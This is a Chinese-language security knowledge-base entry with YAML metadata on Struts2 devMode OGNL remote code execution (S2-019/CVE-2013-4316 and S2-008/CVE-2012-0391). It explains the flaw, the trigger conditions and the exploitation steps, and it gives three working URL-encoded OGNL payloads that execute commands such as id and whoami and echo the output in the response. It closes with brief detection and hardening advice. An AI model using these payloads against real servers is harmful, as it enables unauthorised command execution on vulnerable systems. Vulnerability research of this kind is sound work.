---
id: web-java-framework-struts2-s2-019-s2-008-devmode-debug-command-ognl-rce
title: Struts2 devMode 调试参数 debug=command&expression= 的 OGNL 求值 RCE（S2-019/CVE-2013-4316、S2-008/CVE-2012-0391 的 devMode 分支）
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-devmode-debug-command-expression-ognl
tags:
- java
- struts2
- ognl
- rce
- devmode
- debugging-interceptor
- cve-2013-4316
- cve-2012-0391
cve:
- CVE-2013-4316
- CVE-2012-0391
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: 'S2-019: Struts 2.0.0 - Struts 2.3.15.1；S2-008: 2.1.0 - 2.3.1（原文标记）'
verification:
  verified_by: V1341
  verified_at: '2026-12-17T02:07:40+08:00'
  notes: 已对照原文全文与图 15 核对：S2-019 2.0.0-2.3.15.1 与 S2-008 2.1.0-2.3.1 版本、devMode debug=command&expression 的 3 条 PoC、UNIXProcess 无回显说明与原文一致
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-019-s2-008-devmode-debug-command-ognl-rce/
draft: false
kb_aliases:
- S2-019
- S2-008
- CVE-2013-4316
- CVE-2012-0391
- devMode debug command
- debug=command expression
- Struts2 devMode RCE
- DebuggingInterceptor OGNL
---

## 一句话结论

Struts2 配置 `struts.devMode=true` 时，调试参数 `debug=command&expression=<OGNL>` 会被当作 OGNL 表达式求值：把 `Runtime.exec`/ProcessBuilder + IOUtils.toString 之类的表达式放进 `expression` 参数即可执行命令并回显（S2-019 影响 2.0.0–2.3.15.1；S2-008 的 devMode debug 分支影响 2.1.0–2.3.1）。

## 原理

- 开启 `struts.devMode=true`（`<constant name="struts.devMode" value="true" />`）时框架启用调试参数：`debug=command` + `expression=<OGNL>` 被当作 OGNL 表达式求值。
- S2-019（原文影响版本 2.0.0 - 2.3.15.1）：原文给出的漏洞成因就是 devMode 常量开启，PoC 用 `/example/HelloWorld.action?debug=command&expression=...`。
- S2-008（原文影响版本 2.1.0 - 2.3.1）：原文称漏洞主要是对传入参数没有严格限制、多个地方可以执行恶意代码：第一种同 S2-007（异常处理时 OGNL）；第二种 cookie 方式受 Tomcat 对 cookie 名的限制较鸡肋；第四种需要开启 devMode 的 debug 模式（原文复现即采用第四种）。
- 表达式需先放行静态方法调用：`#_memberAccess["allowStaticMethodAccess"]=true`（或 `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS`）、`#context["xwork.MethodAccessor.denyMethodExecution"]=new java.lang.Boolean(false)`，再 `@java.lang.Runtime@getRuntime().exec(...)`。
- 回显要点：只 `exec` 会得到 `java.lang.UNIXProcess@...`（原文 vulhub PoC 不好使的原因）；需用 `@org.apache.commons.io.IOUtils@toString(...getInputStream())` 或 BufferedReader 读输出写 response。

## 触发条件

- 目标 Struts2 配置 `struts.devMode=true`（生产环境误开）。
- 版本处于 S2-008（2.1.0 - 2.3.1）或 S2-019（2.0.0 - 2.3.15.1）受影响区间。
- 能访问任意 `.action` 并附加 `debug=command&expression=` 参数。

## 利用步骤

1. 访问任意 `.action`，附加 `?debug=command&expression=<OGNL>`。
2. 表达式设置 allowStaticMethodAccess=true 与 denyMethodExecution=false，执行命令并用 IOUtils.toString 回显（见 PoC）。

## PoC

S2-008 有回显（原文）：

```text
/S2-008/devmode.action?debug=command&expression=%28%23_memberAccess%5B%22allowStaticMethodAccess%22%5D%3Dtrue%2C%23foo%3Dnew%20java.lang.Boolean%28%22false%22%29%20%2C%23context%5B%22xwork.MethodAccessor.denyMethodExecution%22%5D%3D%23foo%2C@org.apache.commons.io.IOUtils@toString%28@java.lang.Runtime@getRuntime%28%29.exec%28%27id%27%29.getInputStream%28%29%29%29
```

S2-019（原文）：

```text
/example/HelloWorld.action?debug=command&expression=%23a%3D%28new%20java.lang.ProcessBuilder%28%27ipconfig%27%29%29.start%28%29%2C%23b%3D%23a.getInputStream%28%29%2C%23c%3Dnew%20java.io.InputStreamReader%28%23b%29%2C%23d%3Dnew%20java.io.BufferedReader%28%23c%29%2C%23e%3Dnew%20char%5B500000%5D%2C%23d.read%28%23e%29%2C%23out%3D%23context.get%28%27com.opensymphony.xwork2.dispatcher.HttpServletResponse%27%29%2C%23out.getWriter%28%29.println%28new%20java.lang.String%28%23e%29%29%2C%20%23d.read%28%23e%29%2C%23out.getWriter%28%29.println%28new%20java.lang.String%28%23e%29%29%20%2C%20%23d.read%28%23e%29%2C%23out.getWriter%28%29.println%28new%20java.lang.String%28%23e%29%29%20%2C%23out.getWriter%28%29.flush%28%29%2C%23out.getWriter%28%29.close%28%29
```

S2-019（原文，`_memberAccess=DEFAULT_MEMBER_ACCESS` 版本）：

```text
/example/HelloWorld.action?debug=command&expression=%23_memberAccess%3d@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS,%23req%3d%23context.get(%27co%27%2b%27m.open%27%2b%27symphony.xwo%27%2b%27rk2.disp%27%2b%27atcher.HttpSer%27%2b%27vletReq%27%2b%27uest%27),%23resp%3d%23context.get(%27co%27%2b%27m.open%27%2b%27symphony.xwo%27%2b%27rk2.disp%27%2b%27atcher.HttpSer%27%2b%27vletRes%27%2b%27ponse%27),%23resp.setCharacterEncoding(%27UTF-8%27),%23resp.getWriter().print(@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec(%22whoami%22).getInputStream())),%23resp.getWriter().flush(),%23resp.getWriter().close()
```

原文未在本库环境复跑。

## 变体与关联

- S2-008 的第一种情况（异常处理 OGNL）：[[web-java-framework-struts2-s2-007-conversion-error-override-ognl-rce]]。
- 同系列语义 OGNL 入口：[[web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce]]、[[web-java-framework-struts2-s2-045-content-type-ognl-rce]]。
- CVE 公开映射：S2-008 = CVE-2012-0391，S2-019 = CVE-2013-4316（原文未写 CVE，按公告映射）。
- 边界：devMode 未开启时失效。

## 检测与防御

- 生产环境确保 `struts.devMode=false`；升级到修复版本。
- 检测：URL 出现 `debug=command`、`expression=` 与 OGNL 特征（`_memberAccess`、`Runtime`、`ProcessBuilder`、`IOUtils`）。
